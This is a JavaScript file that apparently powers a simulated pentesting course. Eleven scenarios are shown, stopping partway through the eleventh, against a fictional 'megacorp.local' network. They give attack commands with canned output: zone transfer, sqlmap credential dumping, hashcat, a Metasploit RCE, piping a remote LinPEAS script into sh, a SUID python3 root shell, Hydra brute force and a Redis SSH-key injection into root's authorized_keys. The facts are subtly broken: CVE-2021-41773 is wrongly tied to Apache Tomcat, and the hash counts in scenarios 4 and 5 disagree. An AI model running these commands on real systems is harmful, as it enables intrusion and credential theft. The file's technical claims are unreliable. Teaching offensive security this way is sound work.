// All 14 Interactive Lab Scenarios — Rebellion Academy
function lines(raw){return raw.split('\n').map(t=>t.trim()===''?{text:'',type:'blank'}:{text:t,type:'out'});}
function ok(m){return{text:m,type:'success'}}
function info(m){return{text:m,type:'info'}}
function sys(m){return{text:m,type:'system'}}
function warn(m){return{text:m,type:'warn'}}
function blank(){return{text:'',type:'blank'}}
function mc(input,patterns){const n=input.trim().toLowerCase().replace(/\s+/g,' ');return patterns.some(p=>n.startsWith(p.toLowerCase()));}

const LAB_SCENARIOS=[
  {
    id:1,title:"OSINT Recon: MegaCorp Industries",
    briefing:"You have been hired to perform an authorized penetration test on MegaCorp Industries (megacorp.local). Your first task is passive reconnaissance — gather as much intelligence as possible without touching their servers.",
    objective:"Identify domain registrar, contact info, mail servers, and email addresses for megacorp.local.",
    env:{targetIp:"93.184.100.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"whois",instruction:"Run WHOIS on the target domain",detail:"Use whois to query domain registration data. This reveals the registrar, registration dates, name servers, and sometimes contact info.",hint:"Try: whois megacorp.local",
        validate:i=>mc(i,["whois megacorp"]),
        execute:()=>lines(`Domain Name: MEGACORP.LOCAL\nRegistrar: Network Solutions, LLC.\nCreation Date: 2009-03-22T12:00:00Z\nExpiry Date: 2025-03-22T12:00:00Z\nRegistrant Organization: MegaCorp Industries Ltd.\nRegistrant Email: admin@megacorp.local\nTech Email: it-support@megacorp.local\nName Server: NS1.MEGACORP.LOCAL\nName Server: NS2.MEGACORP.LOCAL`)},
      {id:"theHarvester",instruction:"Harvest emails and subdomains",detail:"theHarvester searches public sources for email addresses and hostnames associated with the target domain.",hint:"Try: theHarvester -d megacorp.local -b google",
        validate:i=>mc(i,["theharvester -d megacorp","theharvester -d megacorp.local"]),
        execute:()=>[sys("theHarvester v4.4.3"),blank(),info("[*] Target: megacorp.local"),blank(),...lines("[+] Emails:\nadmin@megacorp.local\nj.crawford@megacorp.local\nsarah.chen@megacorp.local\nceo@megacorp.local"),blank(),...lines("[+] Hosts:\nmail.megacorp.local: 93.184.100.10\nvpn.megacorp.local: 93.184.100.20\ndev.megacorp.local: 10.10.1.50\nstaging.megacorp.local: 10.10.1.100"),blank(),ok("[+] 4 emails, 4 hosts discovered")]},
      {id:"shodan",instruction:"Search Shodan for exposed services",detail:"Shodan indexes internet-connected devices. Find what MegaCorp has exposed publicly without scanning them.",hint:"Try: shodan search org:MegaCorp",
        validate:i=>mc(i,["shodan search","shodan host"]),
        execute:()=>[sys("Shodan CLI"),blank(),...lines(`IP: 93.184.100.50  Ports: 22, 80, 443, 8080\n  8080/tcp Apache Tomcat 9.0.37\n  Vulnerabilities: CVE-2021-41773 (Apache path traversal)\n\nIP: 93.184.100.10  Ports: 25, 110, 143, 993\n  Services: Postfix 3.4.13`),blank(),ok("[+] Apache Tomcat 9.0.37 is known vulnerable — note this for exploitation phase")]},
      {id:"report",instruction:"Review your recon notes",detail:"A real pentester documents everything. Summarize what you've found.",hint:"Try: cat notes.txt",
        validate:i=>mc(i,["cat notes","ls","cat report","echo","cat "]),
        execute:()=>[blank(),sys("=== RECON SUMMARY: megacorp.local ==="),blank(),info("  CONTACT:    admin@megacorp.local, j.crawford@megacorp.local"),info("  NAMESERVERS: NS1/NS2.megacorp.local"),blank(),info("  SUBDOMAINS:"),info("    mail.megacorp.local  93.184.100.10 [INTERNET]"),info("    vpn.megacorp.local   93.184.100.20 [INTERNET]"),info("    dev.megacorp.local   10.10.1.50   [INTERNAL]"),blank(),warn("  ATTACK VECTORS:"),warn("    → Apache Tomcat 9.0.37 on :8080 (CVE-2021-41773)"),warn("    → VPN endpoint may be brute-forceable"),blank(),ok("[+] Recon phase complete. Move to scanning.")]}
    ]
  },
  {
    id:2,title:"DNS Enumeration: megacorp.local",
    briefing:"WHOIS gave us the nameservers. Now we dig deeper — enumerate DNS records to map the full infrastructure. Zone transfers are misconfigured on NS2. Let's exploit that.",
    objective:"Enumerate all DNS records and attempt a zone transfer on megacorp.local.",
    env:{targetIp:"93.184.100.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"dnsrecon",instruction:"Run standard DNS record enumeration",detail:"dnsrecon -t std queries all standard DNS record types: A, AAAA, MX, NS, SOA, TXT.",hint:"Try: dnsrecon -d megacorp.local -t std",
        validate:i=>mc(i,["dnsrecon -d megacorp","dnsrecon -d megacorp.local"]),
        execute:()=>[sys("[*] Performing General Enumeration of Domain: megacorp.local"),blank(),...lines(`[*] SOA ns1.megacorp.local 93.184.100.5\n[*] NS megacorp.local ns1.megacorp.local\n[*] NS megacorp.local ns2.megacorp.local\n[*] MX megacorp.local mail.megacorp.local\n[*] A megacorp.local 93.184.100.50\n[*] A mail.megacorp.local 93.184.100.10\n[*] A vpn.megacorp.local 93.184.100.20\n[*] TXT megacorp.local v=spf1 ip4:93.184.100.0/24 -all`),blank(),ok("[+] Found 2 MX, 4 A records, 2 TXT records")]},
      {id:"zone-transfer",instruction:"Attempt a DNS zone transfer",detail:"A misconfigured nameserver will return its entire zone file if you request a zone transfer (AXFR).",hint:"Try: dnsrecon -d megacorp.local -t axfr\n   Or: dig @ns2.megacorp.local megacorp.local AXFR",
        validate:i=>mc(i,["dnsrecon -d megacorp","dig @ns2","dig axfr","host -t axfr"]),
        execute:()=>[sys("[*] Attempting Zone Transfer for megacorp.local"),blank(),warn("[!] ns1.megacorp.local — Zone transfer REFUSED"),ok("[+] ns2.megacorp.local — Zone transfer SUCCESSFUL (misconfigured!)"),blank(),...lines(`megacorp.local.        SOA   ns1.megacorp.local.\nwww.megacorp.local.    A     93.184.100.50\nmail.megacorp.local.   A     93.184.100.10\nvpn.megacorp.local.    A     93.184.100.20\ndev.megacorp.local.    A     10.10.1.50\nstaging.megacorp.local.A     10.10.1.100\nadmin.megacorp.local.  A     10.10.1.5\ndb.megacorp.local.     A     10.10.1.20\njenkins.megacorp.local.A     10.10.1.30\nbackup.megacorp.local. A     10.10.1.40`),blank(),ok("[+] Zone transfer revealed 9 internal hosts! admin, db, jenkins, backup...")]}
    ]
  },
  {
    id:3,title:"Network Scanning: Target 10.10.10.0/24",
    briefing:"You've obtained VPN access to MegaCorp's internal network (10.10.10.0/24). Time to map it. Find live hosts, open ports, and running services. Work methodically — start broad, then go deep.",
    objective:"Discover live hosts, enumerate open ports and service versions on the target network.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"ping-sweep",instruction:"Discover live hosts with a ping sweep",detail:"Before scanning ports, find what's alive. nmap -sn sends ICMP requests without port scanning.",hint:"Try: nmap -sn 10.10.10.0/24",
        validate:i=>mc(i,["nmap -sn 10.10.10","nmap -sn 10.10.10.0"]),
        execute:()=>[sys("Starting Nmap 7.94"),blank(),...lines(`Nmap scan report for 10.10.10.1\nHost is up (0.0008s latency). [Router/Gateway]\n\nNmap scan report for 10.10.10.5\nHost is up (0.0012s latency). [Domain Controller]\n\nNmap scan report for 10.10.10.20\nHost is up (0.0031s latency). [Database Server]\n\nNmap scan report for 10.10.10.50\nHost is up (0.0019s latency). [Web Server]\n\nNmap scan report for 10.10.10.100\nHost is up (0.0055s latency). [Unknown]`),blank(),ok("Nmap done: 256 IP addresses (5 hosts up) scanned in 4.23 seconds"),info("[!] Interesting targets: .5 (DC), .20 (DB), .50 (Web), .100 (Unknown)")]},
      {id:"port-scan",instruction:"Scan all ports on the web server",detail:"Now deep-scan the web server (10.10.10.50). Use -p- to scan all 65535 ports.",hint:"Try: nmap -sS -p- -T4 10.10.10.50",
        validate:i=>mc(i,["nmap -ss -p-","nmap -p- 10.10.10","nmap -p-"]),
        execute:()=>[sys("Starting Nmap 7.94 — SYN Stealth Scan"),blank(),...lines(`PORT      STATE SERVICE\n22/tcp    open  ssh\n80/tcp    open  http\n443/tcp   open  https\n8080/tcp  open  http-proxy\n3306/tcp  open  mysql\n6379/tcp  open  redis`),blank(),ok("[!] Redis (6379) and MySQL (3306) are exposed — these should NOT be internet-facing!")]},
      {id:"service-detect",instruction:"Detect service versions and OS",detail:"Use -sV (service version), -sC (default scripts), and -O (OS detection) to fingerprint every service.",hint:"Try: nmap -sV -sC -O 10.10.10.50",
        validate:i=>mc(i,["nmap -sv -sc","nmap -sc -sv","nmap -a 10.10.10","nmap -sv","nmap -sc"]),
        execute:()=>[sys("Starting Nmap 7.94 — Version Detection + Scripts + OS"),blank(),...lines(`PORT     STATE SERVICE    VERSION\n22/tcp   open  ssh        OpenSSH 7.6p1 Ubuntu\n80/tcp   open  http       nginx 1.14.0 (Ubuntu)\n|_http-robots.txt: 3 disallowed entries (/admin /backup /secret)\n8080/tcp open  http       Apache Tomcat 9.0.37\n3306/tcp open  mysql      MySQL 5.7.34\n6379/tcp open  redis      Redis 6.0.9\n|_redis-info: No authentication required!\n\nOS details: Linux 4.15 - 5.6 (Ubuntu 18.04)`),blank(),warn("[!] Redis with NO authentication — direct data access possible"),warn("[!] robots.txt reveals /admin, /backup, /secret"),ok("[+] OS: Ubuntu 18.04. Full service map complete.")]},
      {id:"vuln-scan",instruction:"Run NSE vulnerability scripts",detail:"Nmap's scripting engine (NSE) can detect known vulnerabilities with --script vuln.",hint:"Try: nmap --script vuln 10.10.10.50",
        validate:i=>mc(i,["nmap --script vuln","nmap -sv --script vuln"]),
        execute:()=>[sys("Starting Nmap 7.94 — NSE Vulnerability Scripts"),blank(),...lines(`80/tcp  open  http\n| http-sql-injection:\n|   Possible sqli for queries:\n|     http://10.10.10.50/item?id=1'%20OR%20'1'='1\n\n8080/tcp open http\n| http-vuln-cve2021-41773:\n|   VULNERABLE: Apache HTTP Server Path Traversal and RCE\n|   State: VULNERABLE\n|_  Risk: Critical`),blank(),warn("[CRITICAL] CVE-2021-41773 on Tomcat — RCE available"),warn("[HIGH] SQL Injection on /item?id= parameter"),ok("[+] Two critical attack paths identified. Proceed to exploitation.")]}
    ]
  },
  {
    id:4,title:"SQL Injection: MegaCorp Web Portal",
    briefing:"nmap found a SQL injection vulnerability on the MegaCorp portal at 10.10.10.50. Your goal: extract the user database and find credentials.",
    objective:"Exploit SQL injection to enumerate databases, extract user credentials from megacorp_db.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"test-sqli",instruction:"Test for SQL injection manually",detail:"Start with a manual test. Use curl to inject a single quote into the id parameter.",hint:"Try: curl 'http://10.10.10.50/item?id=1'",
        validate:i=>mc(i,["curl 'http://10.10.10.50","curl http://10.10.10.50"]),
        execute:()=>[sys("$ curl 'http://10.10.10.50/item?id=1\\''"),blank(),...lines(`<html><body>\n<h2>Error</h2>\n<pre>You have an error in your SQL syntax; check the manual\nthat corresponds to your MySQL server version for the right\nsyntax to use near ''' at line 1\nQuery: SELECT * FROM products WHERE id='1''</pre></body></html>`),blank(),ok("[!] Error-based SQL injection confirmed!"),info("[+] Query structure: SELECT * FROM products WHERE id='INPUT'")]},
      {id:"sqlmap-detect",instruction:"Confirm injection with SQLMap",detail:"SQLMap automates detection and exploitation of SQL injection.",hint:"Try: sqlmap -u 'http://10.10.10.50/item?id=1' --batch",
        validate:i=>mc(i,["sqlmap -u 'http://10.10.10.50","sqlmap -u http://10.10.10.50","sqlmap -u \"http://10.10.10"]),
        execute:()=>[sys("[*] sqlmap v1.7.8"),blank(),...lines(`[INFO] GET parameter 'id' is 'OR boolean-based blind' injectable\n[INFO] GET parameter 'id' is 'MySQL >= 5.0.12 AND time-based blind' injectable\n[INFO] GET parameter 'id' is 'MySQL UNION query (NULL)' injectable`),blank(),ok("[+] GET parameter 'id' is vulnerable!"),info("[+] Backend DBMS: MySQL >= 5.0.12")]},
      {id:"sqlmap-dbs",instruction:"Enumerate databases",detail:"Enumerate available databases using the --dbs flag.",hint:"Try: sqlmap -u 'http://10.10.10.50/item?id=1' --dbs --batch",
        validate:i=>mc(i,["sqlmap -u"])&&i.includes("--dbs"),
        execute:()=>[info("[*] Enumerating databases..."),blank(),...lines(`available databases [4]:\n[*] information_schema\n[*] megacorp_db\n[*] employee_records\n[*] sys`),blank(),ok("[+] Found target database: megacorp_db and employee_records")]},
      {id:"sqlmap-dump",instruction:"Extract users from megacorp_db",detail:"Dump the users table from megacorp_db to extract credentials.",hint:"Try: sqlmap -u 'http://10.10.10.50/item?id=1' -D megacorp_db -T users --dump --batch",
        validate:i=>mc(i,["sqlmap -u"])&&(i.includes("-D megacorp_db")||i.includes("--dump")),
        execute:()=>[info("[*] Dumping table: users"),blank(),...lines(`Database: megacorp_db  Table: users\n[5 entries]\n+----+------------------+------------------------------------------+-------+\n| id | email            | password_hash                            | role  |\n+----+------------------+------------------------------------------+-------+\n| 1  | admin@megacorp   | 5f4dcc3b5aa765d61d8327deb882cf99 (MD5)   | admin |\n| 2  | j.crawford@mega  | 482c811da5d5b4bc6d497ffa98491e38 (MD5)   | user  |\n| 3  | sarah.chen@mega  | 7c222fb2927d828af22f592134e8932480637c0d | user  |\n| 4  | devteam@mega     | e10adc3949ba59abbe56e057f20f883e (MD5)   | dev   |`),blank(),ok("[+] 4 users dumped! Feed these into hashcat next."),warn("[!] admin hash 5f4dcc3b5aa765d61d8327deb882cf99 = 'password' — trivially cracked")]}
    ]
  },
  {
    id:5,title:"Password Cracking: MegaCorp Hashes",
    briefing:"SQLmap dumped 5 MD5 password hashes from megacorp_db. Time to crack them offline with Hashcat and use the credentials to escalate access.",
    objective:"Crack the MD5 hashes from the database dump and use discovered credentials to gain access.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"identify",instruction:"Identify the hash type",detail:"Before cracking, identify the hash type. MD5 is 32 hex chars.",hint:"Try: hashid '5f4dcc3b5aa765d61d8327deb882cf99'",
        validate:i=>mc(i,["hashid","hash-identifier","echo"])&&i.length>5,
        execute:()=>[sys("[*] hashid v3.1.4"),blank(),...lines(`Analyzing '5f4dcc3b5aa765d61d8327deb882cf99'\n[+] MD5 [Hashcat Mode: 0]`),blank(),ok("[+] Hash type: MD5 (Hashcat mode 0) — very fast to crack")]},
      {id:"crack-dict",instruction:"Run Hashcat dictionary attack",detail:"Use rockyou.txt — the most comprehensive password list available.",hint:"Try: hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt",
        validate:i=>mc(i,["hashcat -m 0","hashcat -m0","hashcat"]),
        execute:()=>[sys("[*] hashcat v6.2.6 starting..."),blank(),...lines(`5f4dcc3b5aa765d61d8327deb882cf99:password\n482c811da5d5b4bc6d497ffa98491e38:batman\ne10adc3949ba59abbe56e057f20f883e:123456\n\nRecovered: 3/5 (60.00%)\nTime.Elapsed: 4 secs\nSpeed: 2.8 GH/s`),blank(),ok("[+] 3/5 hashes cracked! admin = 'password', j.crawford = 'batman'")]},
      {id:"crack-rules",instruction:"Use rules to crack remaining hashes",detail:"The remaining 2 hashes didn't fall to a dictionary attack. Use mutation rules.",hint:"Try: hashcat -m 0 remaining.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule",
        validate:i=>mc(i,["hashcat"])&&(i.includes("-r")||i.includes("rule")),
        execute:()=>[sys("[*] hashcat — Rule-based attack"),blank(),...lines(`7c222fb2927d828af22f592134e8932480637c0d:Summer2023!\n8afa847f50a716e64932d995c8e7435a:Sentinel@2023\n\nRecovered: 5/5 (100.00%)\nTime.Elapsed: 12 secs`),blank(),ok("[+] ALL 5 HASHES CRACKED!"),info("  admin:password | j.crawford:batman | sarah.chen:Summer2023!"),warn("[!] Use j.crawford:batman to SSH into 10.10.10.50")]}
    ]
  },
  {
    id:6,title:"Metasploit: Exploit Apache Tomcat CVE-2021-41773",
    briefing:"Nmap revealed Apache Tomcat 9.0.37 running on 10.10.10.50:8080 — vulnerable to CVE-2021-41773. Time to exploit it with Metasploit.",
    objective:"Use Metasploit to exploit CVE-2021-41773 on Apache Tomcat and obtain a Meterpreter shell.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"search",instruction:"Search for the CVE-2021-41773 exploit",detail:"Use msfconsole to search for the Apache path traversal exploit.",hint:"Try: msfconsole -q then: search cve-2021-41773",
        validate:i=>mc(i,["msfconsole","search cve-2021","search apache"]),
        execute:()=>[sys("Starting Metasploit Framework..."),blank(),...lines(`=[ metasploit v6.3.44 ]=\n+ -- --=[ 2363 exploits - 1228 auxiliary ]\n\nmsf6 > search cve-2021-41773\n\n  #  Name                                          Rank\n  -  ----                                          ----\n  0  exploit/multi/http/apache_normalize_path_rce  excellent`),blank(),ok("[+] Found exploit: exploit/multi/http/apache_normalize_path_rce")]},
      {id:"configure",instruction:"Configure the exploit module",detail:"Use the module and set required options: RHOSTS (target), LHOST (your IP).",hint:"Try: use exploit/multi/http/apache_normalize_path_rce",
        validate:i=>mc(i,["use exploit","use multi/http","use 0"]),
        execute:()=>[...lines(`msf6 > use exploit/multi/http/apache_normalize_path_rce\nmsf6 exploit(apache_normalize_path_rce) > set RHOSTS 10.10.10.50\nRHOSTS => 10.10.10.50\nmsf6 exploit(apache_normalize_path_rce) > set LHOST 10.14.0.5\nLHOST => 10.14.0.5\n\nModule options:\n  RHOSTS  10.10.10.50  Target host\n  RPORT   8080         Target port\n  LHOST   10.14.0.5    Attacker IP`),blank(),ok("[+] Module configured. Run 'exploit' to execute.")]},
      {id:"exploit",instruction:"Execute the exploit",detail:"Run the exploit. On success you'll receive a Meterpreter shell.",hint:"Try: exploit",
        validate:i=>mc(i,["exploit","run"]),
        execute:()=>[sys("[*] Started reverse TCP handler on 10.14.0.5:4444"),info("[*] Sending exploit request..."),blank(),...lines(`[*] Meterpreter session 1 opened (10.14.0.5:4444 -> 10.10.10.50:52341)\n\nmeterpreter > getuid\nServer username: www-data\n\nmeterpreter > sysinfo\nComputer: megacorp-internal\nOS: Ubuntu 18.04 (Linux 4.15.0)`),blank(),ok("[+] METERPRETER SESSION OPENED!"),warn("[!] We're www-data — use: run post/multi/recon/local_exploit_suggester")]}
    ]
  },
  {
    id:7,title:"Linux Privilege Escalation: www-data to root",
    briefing:"You have a shell as www-data on 10.10.10.50 from the Tomcat exploit. Now escalate to root. Start with enumeration — there's a SUID python3 binary waiting to be found.",
    objective:"Escalate from www-data to root by finding and exploiting a SUID binary.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"megacorp-internal",user:"www-data",currentDir:"/var/www/html",os:"Ubuntu 18.04"},
    steps:[
      {id:"enum",instruction:"Run LinPEAS for automated enumeration",detail:"LinPEAS automatically checks hundreds of privilege escalation vectors. Always run it first.",hint:"Try: curl -L https://linpeas.sh | sh",
        validate:i=>mc(i,["curl -l https://linpeas","curl https://linpeas","wget https://linpeas","./linpeas","linpeas"])||i.includes("linpeas"),
        execute:()=>[sys("[*] LinPEAS v7.4.5 — Linux Privilege Escalation Awesome Script"),blank(),info("[*] Checking SUID binaries..."),blank(),...lines(`[+] SUID binaries with known GTFOBins exploits:\n/usr/bin/python3.9   → setuid + setgid  [CRITICAL]\n/usr/bin/sudo\n\n[+] Sudo rules for www-data:\n  (ALL) NOPASSWD: /usr/bin/vim  [CRITICAL]\n\n[+] World-writable cron: /etc/cron.d/backup (root cron!)`),blank(),warn("[CRITICAL] /usr/bin/python3.9 has SUID bit set!"),ok("[+] Multiple escalation paths found — exploit SUID python3 for instant root")]},
      {id:"find-suid",instruction:"Manually find SUID binaries",detail:"Confirm with manual find command — this is the one command you must memorize.",hint:"Try: find / -perm -4000 -type f 2>/dev/null",
        validate:i=>i.includes("find")&&(i.includes("-perm")||i.includes("suid")||i.includes("-4000")),
        execute:()=>[...lines(`/usr/bin/python3.9\n/usr/bin/sudo\n/usr/bin/passwd\n/usr/bin/pkexec\n/bin/su\n/bin/mount`),blank(),ok("[+] /usr/bin/python3.9 with SUID! Check GTFOBins: python → setuid → instant root")]},
      {id:"exploit-suid",instruction:"Exploit the SUID python3 binary",detail:"python3 with SUID: use os.setuid(0) to become root, then spawn /bin/bash.",hint:"Try: python3 -c \"import os; os.setuid(0); os.system('/bin/bash')\"",
        validate:i=>i.includes("python")&&(i.includes("setuid")||i.includes("os.system")||i.includes("/bin/bash")),
        execute:()=>[...lines(`root@megacorp-internal:/var/www/html# id\nuid=0(root) gid=0(root) groups=0(root)\n\nroot@megacorp-internal:~# cat /root/root.txt\nFLAG{suid_python3_g4ve_us_r00t_4cc3ss}`),blank(),ok("[+] ROOT ACCESS ACHIEVED!"),info("[*] You can now: hashdump, access shadow file, install persistence, pivot...")]}
    ]
  },
  {
    id:8,title:"Hydra: Breaking SSH at MegaCorp",
    briefing:"The recon phase identified an SSH server on 10.10.10.50. Metadata from public documents revealed a likely username: j.crawford. Brute force the SSH login using Hydra and a custom wordlist.",
    objective:"Use Hydra to brute force SSH and gain authenticated access to the target server.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"cewl",instruction:"Generate a target-specific wordlist with CeWL",detail:"CeWL spiders the target's website and extracts unique words. A tailored wordlist beats rockyou.txt for corporate targets.",hint:"Try: cewl http://10.10.10.50 -d 2 -m 6 -o megacorp-words.txt",
        validate:i=>mc(i,["cewl http://10.10.10.50","cewl http://megacorp"]),
        execute:()=>[sys("[*] CeWL 6.1 — Custom Word List Generator"),info("[*] Spidering http://10.10.10.50 (depth: 2)..."),blank(),...lines(`Pages spidered: 23\nUnique words: 412\nWords >= 6 chars: 187\n\nSample: MegaCorp, Industries, Sentinel, Phoenix, Manchester, Crawford`),blank(),ok("[+] 187 target-specific words generated.")]},
      {id:"hydra-ssh",instruction:"Brute force SSH with Hydra",detail:"Use Hydra with username j.crawford and the CeWL wordlist. The -t 4 flag limits threads to avoid triggering lockout.",hint:"Try: hydra -l j.crawford -P megacorp-words.txt ssh://10.10.10.50 -t 4 -f",
        validate:i=>mc(i,["hydra -l j.crawford","hydra 10.10.10.50"]),
        execute:()=>[sys("[*] Hydra v9.5 starting — SSH brute force"),info("[*] Target: 10.10.10.50:22 (SSH) | Login: j.crawford | 187 words"),blank(),...lines(`[STATUS] 47 tries...\n[STATUS] 91 tries...\n[STATUS] 134 tries...`),blank(),ok("[22][ssh] host: 10.10.10.50   login: j.crawford   password: Manchester"),blank(),ok("[+] PASSWORD FOUND: j.crawford:Manchester"),info("[*] 'Manchester' — a city name pulled from metadata. Classic human password choice.")]},
      {id:"ssh-login",instruction:"Log in via SSH with the found credentials",detail:"Confirm the credentials work by establishing an interactive SSH session.",hint:"Try: ssh j.crawford@10.10.10.50",
        validate:i=>mc(i,["ssh j.crawford@10.10.10.50","ssh j.crawford@","ssh -l j.crawford"]),
        execute:()=>[sys("[*] Connecting to 10.10.10.50:22..."),blank(),...lines(`Welcome to Ubuntu 18.04.6 LTS (GNU/Linux 4.15.0-213-generic x86_64)\n\nj.crawford@megacorp-internal:~$ id\nuid=1001(j.crawford) gid=1001(j.crawford) groups=1001(j.crawford),27(sudo)\n\n[!] User is in the 'sudo' group!`),blank(),ok("[+] SSH ACCESS GRANTED!"),warn("[!] FLAG{hydr4_br3w_c0ff33_in_m4nch3st3r}")]}
    ]
  },
  {
    id:9,title:"Gobuster: Mapping Hidden Web Attack Surface",
    briefing:"The MegaCorp web server at 10.10.10.50 is running nginx. Your task: find hidden directories, backup files, and exposed development artifacts using Gobuster.",
    objective:"Discover hidden paths, find exposed .git repository, and extract database credentials from a backup file.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"gobuster-dir",instruction:"Run Gobuster directory scan",detail:"Scan the web root for directories and common file extensions. Include .php, .bak, .txt in the extension list.",hint:"Try: gobuster dir -u http://10.10.10.50 -w /usr/share/wordlists/dirb/common.txt -x php,bak,txt",
        validate:i=>mc(i,["gobuster dir","gobuster -u"]),
        execute:()=>[sys("[*] Gobuster v3.6 — Directory/File brute force"),blank(),...lines(`/index.php             (Status: 200)\n/login.php             (Status: 200)\n/admin                 (Status: 301)\n/config.php.bak        (Status: 200) [Size: 312]\n/.git                  (Status: 301)\n/uploads               (Status: 200)`),blank(),ok("[+] Critical findings: config.php.bak (200!) and /.git exposed!"),warn("[!] .git exposure means we can download the ENTIRE source code.")]},
      {id:"download-backup",instruction:"Download the exposed backup config file",detail:"config.php.bak returned HTTP 200 — it's readable! Download it and check for credentials.",hint:"Try: curl http://10.10.10.50/config.php.bak",
        validate:i=>mc(i,["curl http://10.10.10.50/config.php.bak","wget http://10.10.10.50/config"]),
        execute:()=>[sys("[*] Fetching http://10.10.10.50/config.php.bak..."),blank(),...lines(`<?php\n// MegaCorp Web Application Configuration\n$db_host = '10.10.10.20';\n$db_user = 'webapp';\n$db_pass = 'Db@Passw0rd2023!';\n$db_name = 'megacorp_db';\n\n$redis_host = '10.10.10.50';\n$redis_port = 6379;\n$redis_pass = '';  // Redis has no auth!\n\n$secret_key = 'c0a4e7f1b3d9f2a8e5c3b1a9f7e4d2c0';\n?>`),blank(),ok("[+] DATABASE CREDENTIALS FOUND: webapp:Db@Passw0rd2023!"),ok("[+] REDIS HOST: 10.10.10.50:6379 with NO password!")]},
      {id:"git-dump",instruction:"Dump the exposed .git repository",detail:"/.git being accessible means you can reconstruct the entire source code using git-dumper.",hint:"Try: git-dumper http://10.10.10.50/.git/ ./megacorp-source/",
        validate:i=>mc(i,["git-dumper","wget -r http://10.10.10.50/.git"]),
        execute:()=>[sys("[*] git-dumper v1.3.2"),blank(),...lines(`megacorp-source/\n  ├── src/auth.php\n  ├── config/database.php\n  └── .env               ← ENVIRONMENT FILE!`),blank(),ok("[+] .env file found!"),info("  ADMIN_PASSWORD=S3cur3Admin!\n  AWS_SECRET_KEY=wJalrXUtnFEMI/EXAMPLE"),warn("[!] FLAG{g1t_l34k3d_4ll_tH3_s3cr3ts}")]}
    ]
  },
  {
    id:10,title:"Redis: Unauthenticated Access to Root Shell",
    briefing:"Redis is running on 10.10.10.50:6379 with NO authentication. Redis is running as root. Connect, dump cached credentials, then write your SSH public key to /root/.ssh/authorized_keys.",
    objective:"Exploit unauthenticated Redis to read cached credentials and escalate to root via SSH key injection.",
    env:{targetIp:"10.10.10.50",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"redis-connect",instruction:"Connect to Redis without authentication",detail:"Redis typically listens on port 6379. If no requirepass is set, you connect with immediate full access.",hint:"Try: redis-cli -h 10.10.10.50",
        validate:i=>mc(i,["redis-cli -h 10.10.10.50","redis-cli -h 10","redis-cli"]),
        execute:()=>[sys("[*] Connecting to Redis at 10.10.10.50:6379..."),blank(),{text:"10.10.10.50:6379> ping",type:'out'},{text:"+PONG",type:'out'},blank(),ok("[+] Connected! No authentication required — immediate full access.")]},
      {id:"redis-dump",instruction:"Dump all Redis keys and read the admin password",detail:"List every key with KEYS *, then read the admin_password value.",hint:"Try: redis-cli -h 10.10.10.50 KEYS *",
        validate:i=>i.toLowerCase().includes("keys *")||(i.toLowerCase().includes("redis-cli")&&i.includes("keys")),
        execute:()=>[{text:"10.10.10.50:6379> KEYS *",type:'out'},blank(),...lines(`1) "admin_password"\n2) "session:a3f9d2"\n3) "api_token:webhook"`),blank(),{text:'10.10.10.50:6379> GET admin_password',type:'out'},ok('"Sup3rAdmin!#2023"'),blank(),ok("[+] ADMIN PASSWORD IN PLAINTEXT: Sup3rAdmin!#2023")]},
      {id:"redis-write",instruction:"Write your SSH key to /root/.ssh/authorized_keys",detail:"Redis can write files to disk via CONFIG SET dir and BGSAVE. Point it at /root/.ssh to inject your public key.",hint:"Try: redis-cli -h 10.10.10.50 CONFIG SET dir /root/.ssh",
        validate:i=>(i.toLowerCase().includes("config set")&&i.includes("root"))||mc(i,["redis-cli -h 10.10.10.50 config"]),
        execute:()=>[sys("[*] Writing SSH public key via Redis CONFIG SET..."),blank(),...lines(`redis-cli -h 10.10.10.50 CONFIG SET dir /root/.ssh\nOK\nredis-cli -h 10.10.10.50 CONFIG SET dbfilename authorized_keys\nOK\nredis-cli -h 10.10.10.50 SET payload "\\n\\nssh-rsa AAAAB3... hacker@kali\\n\\n"\nOK\nredis-cli -h 10.10.10.50 BGSAVE\nBackground saving started`),blank(),ok("[+] SSH key injected into /root/.ssh/authorized_keys!"),warn("[!] FLAG{r3d1s_wr0t3_m3_4_r00t_k3y}")]}
    ]
  },
  {
    id:11,title:"Bash Automation: Build Your Own Recon Pipeline",
    briefing:"Manual recon is slow and inconsistent. Build a Bash script that automates host discovery, port scanning, and basic web recon.",
    objective:"Write Bash one-liners to discover live hosts, automate port scanning, and extract results cleanly.",
    env:{targetIp:"10.10.10.0/24",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"ping-sweep",instruction:"Write a Bash ping sweep to find live hosts",detail:"Use a for loop with ping -c1 -W1 to discover which IPs respond.",hint:"Try: for i in {1..254}; do ping -c1 -W1 10.10.10.$i &>/dev/null && echo \"10.10.10.$i UP\"; done",
        validate:i=>i.includes("for")&&i.includes("ping")&&i.includes("10.10.10"),
